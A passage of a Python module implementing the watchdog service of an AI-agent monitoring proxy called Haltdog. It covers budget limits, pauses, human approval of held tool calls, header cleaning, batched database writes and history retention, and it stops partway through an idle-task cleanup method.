"""The watchdog service: identifies who is calling, gates requests, evaluates rules,
pauses or resumes, persists, and raises alerts.

Hot path (``gate`` and ``evaluate``) is in-memory only. Persistence and alerts run as
background tasks so they never add latency to the agent's traffic.
"""

from __future__ import annotations

import asyncio
import fnmatch
import hashlib
import json
import logging
import os
import re
import threading
import time
import unicodedata
from collections import OrderedDict, deque
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Callable
from urllib.parse import urlsplit

import httpx
from sqlalchemy.exc import DBAPIError

from . import brand, net, pricing
from .redact import redact, remember as remember_secret
from . import adapt, helper, network, selfcheck, wire
from .activity import Activities, describe
from .alerts.channels import Alert, TelegramChannel, WebhookChannel
from .config import LIMITS, Settings, check_limit
from .lookalike import latin, one_dash, same_name, seen
from .proxy.breaker import CircuitBreaker
from .proxy.health import ProviderHealth
from .proxy.protocols import RequestInfo, ResponseAccumulator, ToolCall, sha
from .rules import constraints, danger
from .rules import pack as rule_pack
from .rules.engine import CRITICAL, INFO, RULES, WARN, Guardrails, RuleEngine, SignalDraft, StepInput, guardrails_from
from .rules.fingerprints import command_of
from .rules.mask import TooSlow, find_personal_ids, listed, mask, personal_id_spans, secret_spans, secrets_as_written, sentence, within
from .rules.pseudonym import Pseudonyms, Tables
from .rules.stopwords import stop_phrase, what_was_typed
from .store import PRESET_TOOL, Repository, StepWrite, day_of, new_id, now_ms
from .money import fmt as money_fmt

log = logging.getLogger("haltdog")

# Early test plans named the headers X-AI-Monitor-* (and x-aimonitor-*): they are not read, so say once which to send
_OLD_HEADER = re.compile(r"^x-ai-?monitor-([a-z-]+)$")
_old_headers_seen: set[str] = set()


def _warn_old_headers(headers: Any) -> None:
    try:
        names = [k.lower() for k in headers.keys()]
    except Exception:
        return
    for name in names:
        m = _OLD_HEADER.match(name) if name.startswith("x-ai") else None
        if m and name not in _old_headers_seen and len(_old_headers_seen) < 32:
            _old_headers_seen.add(name)
            log.warning("Header %s is the old AI Monitor name and is not read; send %s%s instead", name,
                        brand.HEADER_PREFIX, m.group(1))

_SAFE_ID = re.compile(r"[^A-Za-z0-9_.:\-]")

SETTING_KEYS = {
    "mode", "fail_open", "record_level", "daily_budget_usd", "burst_cost_usd", "burst_tokens", "drift_steps",
    "loop_repeat", "spend_per_minute_usd", "max_steps_per_session", "max_tokens_per_session", "tokens_per_minute",
    "requests_per_minute", "telegram_bot_token", "telegram_chat_id",
    "webhook_url", "webhook_secret", "public_url", "offline", "retention_days", "global_pause", "language", "currency",
    "aud_per_usd", "approval_wait_s", "project_daily_budget_usd", "customer_daily_budget_usd", "global_daily_budget_usd", "project_budgets", "guarded_tools", "private_folders_ok",
    "allowed_domains", "personal_id_action", "personal_id_media", "allowed_agents", "allowed_projects", "alert_timeout_min",
    "share_hide_words", "weekly_report", "auto_connect", "find_computers", "ai_help", "ai_help_secret", "ai_help_url", "ai_help_model", "timezone", "upstream_breaker", "breaker_failures", "fallback_models",
}


# Batch writer (patch #8): model calls wait in memory and are written together, so the request path never
# waits for the database and a burst of calls costs one transaction instead of hundreds.
WRITE_EVERY_S = 0.1  # how long a quiet writer waits to gather more calls into one transaction
WRITE_BATCH = 500  # most calls per transaction
WRITE_QUEUE_MAX = 20_000  # plain steps beyond this are dropped (counted, logged); stops and alerts never are
# Budget stops are held by the gate's budget check, which lifts at midnight UTC or when a person raises the
# budget. Pausing the agent or task as well would keep it stopped after that, until someone resumed it by hand.
GATE_HELD = frozenset({"B01", "B03", "B05", "B06"})
# Alerts that pause their task when nobody answers them within settings.alert_timeout_min while it keeps going:
# a runaway the person was told about while asleep. A critical signal in Alert only counts too. Budgets have
# their own hold; quality hints (fake completion, shortcuts) never pause.
PAUSE_IF_UNANSWERED = frozenset({"stuck_in_loop", "token_burn_spike", "multi_agent_chatter"})
_UNANSWERED_KEPT = 10_000
_STOPS_KEPT = 10_000
_MACHINES_KEPT = 1_000
_LOOPBACK = ("127.", "::1", "localhost", "testclient")
IDLE_FORGET_S = 86_400  # a task idle this long leaves memory (rule state, counters); it is recalled if it returns
TASKS_KEPT = 5_000  # past this many, tasks idle for an hour leave memory too, the longest idle first


def slug(text: str) -> str:
    """An agent's id from its name: letters and digits of any script (會計 stays 會計), the rest as dashes."""
    text = latin(one_dash(seen(unicodedata.normalize("NFKC", text))), mixed_only=True)
    s = re.sub(r"[\W_]+", "-", text.casefold()).strip("-")
    return s[:60] or "agent"


def masked_url(url: str) -> str:
    """A webhook's address with its path hidden (D4B2-P2-04): in Slack, Discord and most hooks the path is the
    secret. The host and the path's last four characters stay, so the person can tell which hook it is."""
    if not url:
        return ""
    u = urlsplit(url)
    host = u.hostname or ""
    if u.port:
        host += f":{u.port}"
    rest = (u.path or "") + (("?" + u.query) if u.query else "")
    if len(rest.strip("/")) <= 4:
        return f"{u.scheme}://{host}{u.path or ''}"
    return f"{u.scheme}://{host}/•••{rest[-4:]}"


def clean_name(value: str | None) -> str:
    """A name from an x-haltdog-* header as a person would read it: invisible characters (zero-width spaces,
    direction marks, control codes) removed, so "billing\u200b" is the agent "billing" and not a new one with a
    fresh budget."""
    if not value:
        return ""
    try:  # HTTP hands header bytes over as Latin-1; agents send UTF-8 (會計, café)
        value = value.encode("latin-1").decode("utf-8")
    except (UnicodeEncodeError, UnicodeDecodeError):
        pass
    text = "".join(" " if ch.isspace() else ch for ch in seen(unicodedata.normalize("NFKC", value))
                   if ch.isspace() or not unicodedata.category(ch).startswith("C"))
    return " ".join(text.split())[:100]


def _same_words(text: str) -> str:
    """The start of a text for telling a conversation by, however its lines and spaces were written."""
    return " ".join(text[:2000].split())


def _says_little(system: str) -> bool:
    """No system prompt, or one that says next to nothing ("." or "You are a helpful assistant."): it does not make a
    conversation another agent's."""
    return len(system.strip()) < _MEANINGFUL_START


_MEANINGFUL_START = 40  # characters of system prompt + first message before a conversation counts as one
_OWNERS_KEPT = 20_000
_SESSION_RENAME_WINDOW_MS = 3_600_000  # a stopped task restarted under a new task id within an hour stays stopped

# An agent that ignores "do not retry" and resends a refused call in a loop: after a few refusals of one task in a
# minute, each answer waits longer (0.5 s, 1 s, 2 s ... up to settings.retry_slowdown_s), and only the first few
# are listed one by one; the rest of that minute become one line ("37 more refused calls").
_REFUSALS_FREE = 3
_REFUSALS_LISTED = 5
_REFUSAL_WINDOW_S = 60.0
_REFUSAL_TASKS_KEPT = 10_000
_HELD_BACK_MAX = 64  # answers held back at once, across all tasks; past that they go at once


@dataclass
class CallContext:
    provider: str
    protocol: str
    request: RequestInfo
    actor_id: str
    actor_name: str
    session_id: str
    tool: str
    billing: str
    guard: Guardrails
    t_start: float = field(default_factory=time.perf_counter)
    wall_start: float = field(default_factory=time.time)
    gate_ms: float = 0.0
    blocked_by_guard: list[SignalDraft] = field(default_factory=list)
    approved: list[SignalDraft] = field(default_factory=list)  # blocked, then allowed once by a person
    last_guard_drafts: list[SignalDraft] = field(default_factory=list)  # findings of the latest tool-call check
    hide_usage_chunk: bool = False  # we added include_usage; the client did not ask for the usage chunk
    project: str | None = None  # from the x-haltdog-project header; shown in alerts
    pseudo: Pseudonyms | None = None  # X09 replace: this task's placeholder table (memory only)
    traceparent: str | None = None  # W3C trace context the agent sent: the exported span joins its trace
    # The agent, project and task this conversation started under, when it now carries other names
    # (actor id, agent name, project, task id): a pause or a spent budget there still holds.
    renamed_from: tuple[str, str, str | None, str] | None = None
    refusals: int = 0  # refused calls of this task in the current minute, this one included
    machine: str = "local"  # the machine the call came from (x-haltdog-machine, else its address)
    raw_body: bytes | None = None  # the request as sent: the personal-ID guard reads all of it
    held: tuple[int, float] | None = None  # (id, US$) set aside for this call against a budget until it is counted
    said_key: tuple[str, str] | None = None  # the (agent, project) whose standing instruction held this call (U02)
    cap_output: int = 0  # the most output tokens this call may write: what is left of a budget pays for (AUD-13)
    stops_before: frozenset[tuple[str, int]] | None = None  # the stops on it as it was sent (D4B1-P1-01)
    stream_block: Block | None = None  # why its answer was withheld or cut (R3-03 security events, spans)
    stream_cut: bool = False  # a stop cut the answer off while it was coming in


@dataclass
class Unanswered:
    """The oldest alert about a task that nobody has answered yet."""

    since: float  # time.time()
    signal_id: str
    rule_id: str
    label: str
    summary: str
    scope: str
    actor_id: str


@dataclass
class Block:
    message: str
    code: str
    rule_id: str | None = None
    detail: str = ""  # what was found, for the alert (never the data itself)
    retry_after: int = 0  # seconds: a refusal that passes by itself (calls still on their way), answered 429


@dataclass
class Approval:
    """A dangerous tool call held for a person. The id is single-use; the hash ties the answer to this exact call."""

    id: str
    session_id: str
    agent: str
    project: str | None
    rule_id: str | None
    summary: str
    tool: str
    preview: str
    call_hash: str
    created_ms: int
    expires_ms: int
    future: asyncio.Future
    decided_by: str | None = None
    actor_id: str = ""  # D4B2-P0-02: a pause of its agent, machine, project or all agents withdraws it
    machine: str = ""
    # every held call on its own (D3B-P0-01): five orders in one answer are five entries, each shown in full
    calls: list[dict[str, str]] = field(default_factory=list)
    complete: bool = True  # False: a call is too long to show whole, so it can only be denied
    telegram_ok: bool = True  # the Telegram card shows every call in full, so Allow once may be pressed there
    wants: str = ""  # why one person's Allow once is not enough (an add-on's approval check)
    rules: tuple[str, ...] = ()  # every rule that held it, the first one included

    def view(self) -> dict[str, Any]:
        return {"id": self.id, "session_id": self.session_id, "agent": self.agent, "project": self.project,
                "rule_id": self.rule_id, "summary": self.summary, "tool": self.tool, "preview": self.preview,
                "calls": self.calls, "count": len(self.calls) or 1, "complete": self.complete, "wants": self.wants,
                "call_hash": self.call_hash, "created_ms": self.created_ms, "expires_ms": self.expires_ms}


_APPROVAL_CALL_SHOWN = 20_000  # characters of one held call a person reads before allowing it


def approval_calls(calls: list[ToolCall]) -> tuple[list[dict[str, str]], str, bool]:
    """Each held call masked and whole, the text listing them all (numbered when there is more than one), and
    whether every call could be shown in full. Nothing is cut silently: a person never allows what they did
    not see (D3B-P0-01)."""
    items: list[dict[str, str]] = []
    complete = True
    for c in calls:
        text = mask(f"{c.name} {c.args}", limit=None)
        if len(text) > _APPROVAL_CALL_SHOWN:
            text = text[:_APPROVAL_CALL_SHOWN] + f"… [{len(text) - _APPROVAL_CALL_SHOWN:,} more characters not shown]"
            complete = False
        items.append({"tool": c.name, "text": text})
    if len(items) == 1:
        preview = items[0]["text"]
    else:
        preview = "\n\n".join(f"{i}/{len(items)} {it['text']}" for i, it in enumerate(items, 1))
    return items, preview, complete


DEMO_NAMES = ("demo-anthropic", "demo-openai")  # the built-in demo's providers: they reach nothing outside Haltdog


@dataclass
class PauseInfo:
    reason: str
    by: str
    rule_id: str | None
    since_ms: int
    signal_id: str | None = None


# R1-04: a budget refusal says first that it is Haltdog, and a limit the person set: an agent (or a person reading
# its error) took "reached its daily budget" for the provider declining their card
_BUDGET_LEAD = f"{brand.NAME} stopped this call (a spending limit set in {brand.NAME}, not a card or billing "\
               "problem with your provider): "

class Watchdog:
    def __init__(self, settings: Settings, repo: Repository, *, alert_client: httpx.AsyncClient | None = None) -> None:
        self.settings = settings
        self.repo = repo
        self.engine = RuleEngine()
        self.health = ProviderHealth()
        self.breaker = CircuitBreaker()  # H2: providers that keep failing get a short pause
        danger.set_data_dir(settings.data_dir)  # its key file is asked about wherever the folder is (AUD-14)
        self.paused_sessions: dict[str, PauseInfo] = {}
        self.paused_actors: dict[str, PauseInfo] = {}
        self.budget_bonus: dict[str, tuple[str, float]] = {}  # actor -> (UTC day, extra USD) from "+$5 today"
        self.global_bonus: tuple[str, float] = ("", 0.0)  # (budget day, extra USD) added to the total for all (B06)
        self.global_pause: PauseInfo | None = None
        self.actor_cfg: dict[str, dict[str, Any]] = {}
        self.actor_names: dict[str, str] = {}
        self.rule_configs: dict[str, dict[str, Any]] = {}
        self.rule_pack: dict[str, Any] = {}  # R1-03: rules new since the last upgrade watch first
        self._pressed: dict[str, float] = {}  # Telegram buttons that act once per alert (D3-P1-06)
        self.trial_rules: set[str] = set()
        self.cost_today: dict[str, float] = {}
        self.today = day_of(now_ms())
        self.session_seq: dict[str, int] = {}
        self.session_light: dict[str, str] = {}
        self.session_actor: dict[str, str] = {}
        self.known_sessions: set[str] = set()
        self.session_last: dict[str, float] = {}  # last call per task (time.time()), for forget_idle
        self._hook_pause: str | None = None  # what write_hook_pause wrote last
        self.hook_seen: dict[str, dict[str, Any]] = {}  # per tool: its last call the hook checked (read_hook_seen)
        self.tips_cache: dict[int, tuple[float, dict[str, Any]]] = {}  # days -> (time.time(), savings tips)
        self.price_extra = pricing.prices_from(settings.pricing)  # the user's own model prices (haltdog.yaml)
        self.known_actors: set[str] = set()
        self.recent_pauses: dict[str, deque] = {}
        self.pending_eval: dict[str, asyncio.Event] = {}
        self.activity = Activities()  # what each task is doing now, for the agent office (memory only)
        self._tasks: set[asyncio.Task] = set()
        self.selfcheck: Any = None  # selfcheck.Report of the last run
        self.cost_today_customer: dict[tuple[str, str], float] = {}  # (agent, hashed end user) -> US$ today
        self.selfcheck_home: Path | None = None  # whose agent settings to check (tests set it)
        self._checker: asyncio.Task | None = None
        self.adapt_watch = adapt.Watch()  # tools just connected by adapt.py, until their first call decides
        self._adapting: threading.Thread | None = None
        self.adapt_model: Any = None  # tests: the model to ask instead of the one the settings name
        self.helpers = helper.Helpers(self)  # what the computers that joined say runs on them
        self.finder = network.Finder(self)  # work computers on the local network (--lan)
        self._subscribers: set[asyncio.Queue] = set()
        self.stopping = False  # Haltdog is shutting down: live streams end
        self._alert_times: deque = deque(maxlen=60)
        self._not_read: dict[str, str] = {}  # agent -> the day it was last said that its calls can't be read
        self._refused_alerted: dict[str, float] = {}  # task -> when its last X09 refusal was alerted
        self.pseudonyms = Tables()  # X09 replace: placeholder tables per task, in memory only
        # Who started each conversation (actor, name, project, task, when), and when each agent and project
        # name was first seen: a stopped agent cannot start over under a name it makes up.
        self.conv_owner: OrderedDict[str, tuple[str, str, str | None, str, int]] = OrderedDict()
        self.name_first_seen: OrderedDict[str, int] = OrderedDict()
        # every agent that sent a conversation's words: agent -> (its name, project, task)
        self.conv_users: OrderedDict[str, dict[str, tuple[str, str | None, str]]] = OrderedDict()
        self.conv_projects: OrderedDict[str, set[str]] = OrderedDict()  # other projects a conversation has named
        # Refused calls per task this minute: [minute start (monotonic s), refused, not listed one by one]
        self.refusals: OrderedDict[str, list[float]] = OrderedDict()
        self._retry_lines: dict[str, tuple[asyncio.TimerHandle | None, list[float], CallContext, Block]] = {}
        self._held_back = 0
        self._open_audited: float | None = None  # when a fail-open was last put in the audit log (monotonic)
        self._open_since_audit = 0
        self._alert_client = alert_client or net.client()
        self._owns_alert_client = alert_client is None
        self._poller: asyncio.Task | None = None
        self._janitor: asyncio.Task | None = None
        self._wq: deque = deque()  # ("step", StepWrite, after_write | None, events) or ("call", coroutine factory)
        self._wq_wake = asyncio.Event()
        self._wq_now = asyncio.Event()
        self._writer: asyncio.Task | None = None
        self._writing = False
        self.approvals: dict[str, Approval] = {}
        self.media_noted: OrderedDict[str, None] = OrderedDict()  # tasks told their attachments were not read
        self.unanswered: OrderedDict[str, Unanswered] = OrderedDict()  # task -> its oldest unanswered alert
        self.stop_seen: OrderedDict[str, str] = OrderedDict()  # task -> the user's stop message that paused it
        # (agent, project) -> the person's "don't delete until I say", kept outside the conversation (U02)
        self.said: OrderedDict[tuple[str, str], constraints.Hold] = OrderedDict()
        # instructions a person ended in the dashboard or Telegram: the same message, sent again with its
        # conversation, does not hold again (the same words in a new message do)
        self.said_cleared: OrderedDict[tuple[str, str], tuple[str, str, float]] = OrderedDict()
        self.said_waiting: OrderedDict[str, tuple[str, str]] = OrderedDict()  # task -> the hold its last call met
        # conversation -> the (agent, project) whose instruction was given in it: a new agent or project name in the
        # same conversation is still held (U02)
        self.said_conv: OrderedDict[str, tuple[str, str]] = OrderedDict()
        # Add-ons (Pro's night mode) tighten limits for a while: each adjuster gets (agent, its guardrails) and may
        # change them in place; each timeout adjuster maps the configured alert timeout (minutes) to the one in force
        self.guard_adjusters: list[Any] = []
        self.timeout_adjusters: list[Any] = []
        # and add controls of their own (addons.py says how): keys only they know, budgets over several agents or
        # projects, and a second person before a held call runs
        self.key_checks: list[Any] = []
        self.shared_budgets: list[Any] = []
        self.spend_listeners: list[Any] = []
        self.approval_checks: list[Any] = []
        # The agent office: machines agents call from (key -> name, address, new | known | blocked), the machine
        # each agent last called from, and each task's project.
        self.machines: dict[str, dict[str, Any]] = {"local": self._machine_row("local", "", "", True)}
        self.actor_machine: dict[str, str] = {}
        self.session_project: dict[str, str] = {}
        self.paused_projects: dict[str, PauseInfo] = {}
        self.cost_today_project: dict[str, float] = {}
        self.project_case: dict[str, str] = {}  # casefolded project name -> the spelling Haltdog keeps
        # Budget set aside for calls on their way (AUD-03): twenty calls at once on the last dollar of a budget
        # each saw the dollar free. id -> (agent, project, likely US$, most US$, until)
        # (agent, project, likely US$, most US$, expires, (agent, hashed customer) or None)
        self.holds: OrderedDict[int, tuple[str, str | None, float, float, float, tuple[str, str] | None,
                                           frozenset[str]]] = \
            OrderedDict()
        # input tokens of each task's last counted call: a conversation sent again is mostly read from the
        # provider's cache, new input is not (AUD-21)
        self.seen_input: OrderedDict[str, int] = OrderedDict()
        self._hold_seq = 0
        self.call_cost: dict[str, float] = {}  # agent -> a running average of what one call costs
        self.counted: set[str] = set()  # agents with at least one call counted: their calls' cost is known
        self.test_signals: dict[str, float] = {}  # R1-04: tool -> when its test signal reached Haltdog
        self.connection_tests: dict[str, dict[str, Any]] = {}  # R1-04: tool -> its last test from the dashboard
        self._turns: dict[str, asyncio.Event] = {}  # agent -> set when one of its calls on the way is counted
        self.stats = {"requests": 0, "gate_ms_total": 0.0, "rule_ms_max": 0.0, "fail_open": 0}
        self.otel: Any = None  # OtlpExporter when OTEL_EXPORTER_OTLP_ENDPOINT is set
        self.events: Any = None  # eventsink.EventSink when security_events is on (R3-03)
        self.extra_channels: list[Any] = []  # add-on alert channels: factory(wd) -> channel or None

    # ------------------------------------------------------------------ lifecycle
    async def start(self) -> None:
        await self.repo.init()
        kept = getattr(self.repo, "recovered_from", None)
        if kept is not None:
            log.warning("the database could not be read; it was kept as %s and a new one was started", kept)
            await self.repo.audit("haltdog", "database_recovered", {"kept": kept.name})
        self._writer = asyncio.create_task(self._writer_loop())
        await self._apply_saved_settings()
        self.rule_configs = await self.repo.get_rule_configs()
        await self._start_rule_pack()
        self.write_hook_config()
        for a in await self.repo.list_actors():
            self.actor_cfg[a["id"]] = a.get("config") or {}
            self.actor_names[a["id"]] = a["name"]
            if a.get("tool") != PRESET_TOOL:  # an agent added before its first call is still new to the budgets
                self.known_actors.add(a["id"])
            if a.get("paused"):
                self.paused_actors[a["id"]] = PauseInfo(a.get("pause_reason") or "paused", "restore", None, now_ms())
            if a.get("machine") and a["machine"] in self.machines:
                self.actor_machine[a["id"]] = a["machine"]
        for s in await self.repo.paused_sessions():
            self.paused_sessions[s["id"]] = PauseInfo((s.get("meta") or {}).get("pause_reason", "paused"),
                                                      "restore", None, s["last_ms"])
        for s in await self.repo.list_sessions(since_ms=now_ms() - 86_400_000, limit=1000):
            self.session_light[s["id"]] = s["light"]
            self.session_seq[s["id"]] = s["steps"]
            self.session_actor[s["id"]] = s["actor_id"]
            self.session_last[s["id"]] = s["last_ms"] / 1000
            self.known_sessions.add(s["id"])
        await self._load_today()
        for st in await self.repo.steps_since(now_ms() - 900_000):
            if st.get("provider") and not st.get("blocked"):
                self.health.record(st["provider"], st.get("model"), st.get("status_code") or 0,
                                   ttft_ms=st.get("ttft_ms"), latency_ms=st.get("latency_ms"),
                                   tokens_per_s=st.get("tokens_per_s"), error_kind=st.get("error_kind"),
                                   ts=st["created_ms"] / 1000)
        self.restart_poller()
        self._janitor = asyncio.create_task(self._retention_loop())
        self._checker = asyncio.create_task(self._selfcheck_loop())
        self._storage_watch = asyncio.create_task(self._storage_loop())
        self._weekly = asyncio.create_task(self._weekly_loop())
        self.finder.start()
        self._hook_reader = asyncio.create_task(self._hook_shadow_loop())

    async def stop(self) -> None:
        if self._poller:
            self._poller.cancel()
        if self._janitor:
            self._janitor.cancel()
        if self._checker:
            self._checker.cancel()
            await asyncio.gather(self._checker, return_exceptions=True)
        await self.finder.stop()
        if getattr(self, "_storage_watch", None):
            self._storage_watch.cancel()
            await asyncio.gather(self._storage_watch, return_exceptions=True)
        if getattr(self, "_weekly", None):
            self._weekly.cancel()
            await asyncio.gather(self._weekly, return_exceptions=True)
        if getattr(self, "_hook_reader", None):
            self._hook_reader.cancel()
            await asyncio.gather(self._hook_reader, return_exceptions=True)
        for key in list(self._retry_lines):
            self._list_retries(key)
        await self.drain()
        if self._writer:
            self._writer.cancel()
            await asyncio.gather(self._writer, return_exceptions=True)
            self._writer = None
        if self._owns_alert_client:
            await self._alert_client.aclose()
        await self.repo.close()

    async def drain(self, timeout: float = 10.0) -> None:
        """Write everything queued now and wait for background persistence and alerts (tests, shutdown)."""
        deadline = time.time() + timeout
        while time.time() < deadline:
            if (self._wq or self._writing) and self._writer is not None and not self._writer.done():
                self._wq_now.set()
                self._wq_wake.set()
                await asyncio.sleep(0.002)
            elif self._tasks:
                await asyncio.gather(*list(self._tasks), return_exceptions=True)
            else:
                break

    # ------------------------------------------------------------------ batch writer
    def _enqueue(self, job: tuple) -> None:
        if self._writer is None or self._writer.done():
            self.spawn(self._run_jobs([job]))  # not started (scripts, some tests): write right away
            return
        urgent = job[0] != "step" or job[2] is not None  # a stop, a block or an alert: write it now
        # a task's or agent's first call creates its row: dropping it would orphan every later call
        keep = urgent or job[1].session is not None or job[1].actor is not None
        if not keep and len(self._wq) >= WRITE_QUEUE_MAX:
            n = self.stats["write_dropped"] = self.stats.get("write_dropped", 0) + 1
            if n in (1, 10, 100, 1000) or n % 10_000 == 0:
                log.warning("the database is not keeping up: %d call records dropped so far "
                            "(limits, stops and alerts are not affected)", n)
            return
        self._wq.append(job)
        if urgent or len(self._wq) >= WRITE_BATCH:
            self._wq_now.set()
        self._wq_wake.set()

    async def _writer_loop(self) -> None:
        while True:
            await self._wq_wake.wait()
            self._wq_wake.clear()
            if not self._wq_now.is_set():
                try:
                    await asyncio.wait_for(self._wq_now.wait(), WRITE_EVERY_S)
                except asyncio.TimeoutError:
                    pass
            self._wq_now.clear()
            while self._wq:
                self._writing = True
                try:
                    jobs = [self._wq.popleft() for _ in range(min(WRITE_BATCH, len(self._wq)))]
                    await self._run_jobs(jobs)
                except asyncio.CancelledError:
                    raise
                except Exception:  # noqa: BLE001 - the writer must outlive any one bad write
                    log.exception("background write failed")
                finally:
                    self._writing = False

    async def _run_jobs(self, jobs: list[tuple]) -> None:
        """Write every queued call in one transaction, then, in order, what must follow a call (stops, alert
        records) and the block records."""
        items = [job[1] for job in jobs if job[0] == "step"]
        failed: list[StepWrite] = []
        if items:
            for it in items:  # the task's state when written, not when queued (a person may have paused it)
                it.status = "paused" if it.step["session_id"] in self.paused_sessions else "active"
            failed = await self.repo.record_steps(items)
            for it in failed:
                log.error("could not store a call of task %s", it.step["session_id"])
                if it.session:
                    self.known_sessions.discard(it.session["session_id"])
                if it.actor:
                    self.known_actors.discard(it.actor["actor_id"])
        for job in jobs:
            try:
                if job[0] == "step":
                    if job[1] in failed:
                        continue
                    for event in job[3]:
                        self.publish(event)
                    if job[2] is not None:
                        await job[2]()
                else:
                    await job[1]()
            except asyncio.CancelledError:
                raise
            except Exception:  # noqa: BLE001
                log.exception("background write failed")

    def spawn(self, coro: Any) -> asyncio.Task:
        task = asyncio.create_task(coro)
        self._tasks.add(task)
        task.add_done_callback(self._task_done)
        return task

    def _task_done(self, task: asyncio.Task) -> None:
        self._tasks.discard(task)
        if not task.cancelled() and task.exception():
            log.error("background task failed: %r", task.exception())

    # ------------------------------------------------------------------ money and the budget day (D3-P1-07)
    def money(self, usd: float) -> str:
        return money_fmt(usd, self.settings.currency, self.settings.aud_per_usd)

    def _tz(self) -> Any:
        name = (self.settings.timezone or "").strip()
        if not name or name.upper() == "UTC":
            return None
        if getattr(self, "_tz_cache", (None, None))[0] != name:
            try:
                from zoneinfo import ZoneInfo
                self._tz_cache = (name, ZoneInfo(name))
            except Exception:  # noqa: BLE001 - an unknown zone: budgets keep UTC days
                self._tz_cache = (name, None)
        return self._tz_cache[1]

    def budget_day(self, ms: int | None = None) -> tuple[str, int]:
        """(day, its midnight in ms): the day daily budgets count, in Settings > Time zone (UTC when unset)."""
        ms = now_ms() if ms is None else ms
        tz = self._tz()
        if tz is None:
            day = day_of(ms)
            return day, int(datetime.strptime(day, "%Y-%m-%d").replace(tzinfo=timezone.utc).timestamp() * 1000)
        local = datetime.fromtimestamp(ms / 1000, tz)
        start = local.replace(hour=0, minute=0, second=0, microsecond=0)
        return local.strftime("%Y-%m-%d"), int(start.timestamp() * 1000)

    def midnight_words(self) -> str:
        return "midnight UTC" if self._tz() is None else f"midnight {self.settings.timezone} time"

    async def _load_today(self) -> None:
        self.today, midnight = self.budget_day()
        self.cost_today = {}
        if self._tz() is None:
            meters = await self.repo.meter_by_actor(self.today)
        else:  # a local day: spend since local midnight, from the calls themselves
            meters = {a: {"cost_usd": c} for a, c in (await self.repo.cost_by_actor_since(midnight)).items()}
        for a in [*self.known_actors, *(m for m in meters if m not in self.known_actors)]:  # all count for B06
            self.cost_today[a] = float((meters.get(a) or {}).get("cost_usd") or 0.0)
            if self.cost_today[a] > 0:
                self.counted.add(a)  # this agent's calls already have a cost today
        self.cost_today_project = {}
        self.cost_today_customer = {}  # kept in memory only: a restart starts each customer's day again
        self.cost_today_project = await self.repo.cost_by_project_since(midnight)

    async def _apply_saved_settings(self) -> None:
        saved = await self.repo.get_settings()
        for key, value in saved.items():
            if key == "machines":
                for k, m in (value or {}).items():
                    if isinstance(m, dict) and k != "local":
                        self.machines[k] = {**self._machine_row(k, m.get("name") or k, m.get("ip") or "", False),
                                            **{f: m[f] for f in ("status", "first_seen_ms", "last_seen_ms", "left_ms") if m.get(f)}}
                continue
            if key == helper.SETTING:
                self.helpers.load(value)
                continue
            if key == network.SETTING:
                self.finder.load(value)
                continue
            if key == "instructions":
                self._load_instructions(value)
                continue
            if key == "budget_bonus":
                value = value or {}
                for actor, pair in (value.get("agents") or {}).items():
                    if isinstance(pair, list) and len(pair) == 2:
                        self.budget_bonus[actor] = (str(pair[0]), float(pair[1]))
                if isinstance(value.get("all"), list) and len(value["all"]) == 2:
                    self.global_bonus = (str(value["all"][0]), float(value["all"][1]))
                continue
            if key == "pressed_buttons":
                self._pressed = {str(k): float(v) for k, v in (value or {}).items()}
                continue
            if key == "paused_projects":
                for name, p in (value or {}).items():
                    self.paused_projects[name] = PauseInfo(p.get("reason", "paused"), p.get("by", "rule"),
                                                           p.get("rule_id"), p.get("since_ms", now_ms()))
                continue
            if key == "global_pause":
                if value:
                    self.global_pause = PauseInfo(value.get("reason", "all agents paused"), value.get("by", "dashboard"),
                                                  None, value.get("since_ms", now_ms()))
                continue
            if key in SETTING_KEYS and hasattr(self.settings, key) and value is not None:
                if key in LIMITS:
                    try:
                        value = check_limit(key, value)
                    except ValueError as exc:  # saved by an older version that did not check; keep the default
                        log.warning("ignoring the saved setting: %s", exc)
                        continue
                setattr(self.settings, key, value)

    async def update_settings(self, values: dict[str, Any], who: str = "dashboard") -> None:
        clean = {k: v for k, v in values.items() if k in SETTING_KEYS and k != "global_pause"}
        if "fallback_models" in clean and not (isinstance(clean["fallback_models"], dict) and all(
                isinstance(a, str) and isinstance(b, str) and a and b for a, b in clean["fallback_models"].items())):
            raise ValueError("fallback_models must map model names to model names")
        if "breaker_failures" in clean and not (isinstance(clean["breaker_failures"], int)
                                                and 1 <= clean["breaker_failures"] <= 100):
            raise ValueError("breaker_failures must be a whole number from 1 to 100")
        for k, v in clean.items():
            setattr(self.settings, k, v)
        await self.repo.set_settings(clean)
        redacted = {k: "•••" if "token" in k or "secret" in k else masked_url(v) if k == "webhook_url" else v
                    for k, v in clean.items()}
        await self.repo.audit(who, "settings_changed", redacted)
        remember_secret(self.settings.telegram_bot_token, self.settings.webhook_url, self.settings.webhook_secret,
                        self.settings.ai_help_secret)
        if {"telegram_bot_token", "telegram_chat_id"} & clean.keys():
            self.restart_poller()
        if "timezone" in clean:
            await self._load_today()  # budgets count from the new midnight
        if {"mode", "guarded_tools", "allowed_domains", "private_folders_ok"} & clean.keys():
            self.write_hook_config()
        if clean.get("retention_days"):
            self.spawn(self.purge_history())
        self.publish({"type": "settings"})

    # ------------------------------------------------------------------ retention
    async def purge_history(self) -> int:
        """Delete task history older than settings.retention_days (0 = keep everything)."""
        days = int(self.settings.retention_days or 0)
        if days <= 0:
            return 0
        n, gone = await self.repo.purge_before(now_ms() - days * 86_400_000)
        self.forget_sessions(gone)
        if n:
            await self.repo.audit("system", "history_deleted", {"older_than_days": days, "steps": n})
            log.info("deleted %d steps older than %d days", n, days)
        return n

    def forget_sessions(self, ids: Any) -> None:
        """Drop tasks from memory (rule state and counters). A task that comes back is written as a first sight
        (an upsert, so an existing row is kept) and its call numbers continue from the database."""
        for sid in ids:
            if sid in self.paused_sessions:
                continue
            self.known_sessions.discard(sid)
            for d in (self.session_seq, self.session_light, self.session_actor, self.session_last, self.unanswered,
                      self.stop_seen, self.session_project, self.said_waiting):
                d.pop(sid, None)
            ev = self.pending_eval.get(sid)
            if ev is None or ev.is_set():
                self.pending_eval.pop(sid, None)
            self.activity.forget(sid)
            self.engine.forget(sid)

    def forget_idle(self, max_idle_s: float = IDLE_FORGET_S) -> int:
        """A long-running proxy sees new tasks every day (a support bot: one per conversation); without this its
        memory would grow for ever. Paused tasks and tasks waiting for a person stay. Loop detection for a task
        that comes back after this long starts fresh."""
        cutoff = time.time() - max_idle_s
        held = {a.session_id for a in self.approvals.values()}
